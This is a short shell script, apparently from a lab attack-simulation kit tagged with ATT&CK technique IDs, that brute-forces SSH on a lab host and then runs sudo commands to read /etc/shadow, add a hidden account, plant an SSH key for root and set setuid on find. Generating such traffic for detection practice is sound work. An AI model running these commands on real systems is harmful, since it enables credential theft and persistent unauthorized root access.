#!/bin/sh
# Break in, then use sudo for things only root should do (T1548 + T1003.008 / T1136 / T1098 / T1548.001 / T1053).
STEP_TOTAL=3; . /lab/attacks/lib.sh
use_ip
target=$(pick 1 bastion web01)
step "Guessing SSH passwords on $target"
guess "$target" root admin deploy test ubuntu
step "Logging in to $target as $CREDS_USER"
break_in "$target" true
n=$(by_level 0 "$(rand 1 2)" 4)
user="svc_$(rand 100 999)"
step "Becoming root on $target ($((n + 1)) actions)"
# Reading the password hashes is the signature move and always happens; the extras vary per run.
{ echo "sudo cat /etc/shadow"
  pick "$n" "sudo useradd -M -s /bin/sh $user" \
       "sudo sh -c 'mkdir -p /root/.ssh; echo ssh-ed25519 AAAAC3lab attacker >> /root/.ssh/authorized_keys'" \
       "sudo chmod u+s /usr/bin/find" "sudo crontab -l"; } | while IFS= read -r c; do
    ssh_try "$target" "$CREDS_USER" "$CREDS_PASS" "$c > /dev/null 2>&1" && say "$target: $c"
    nap
done
done_attack "privilege escalation finished"
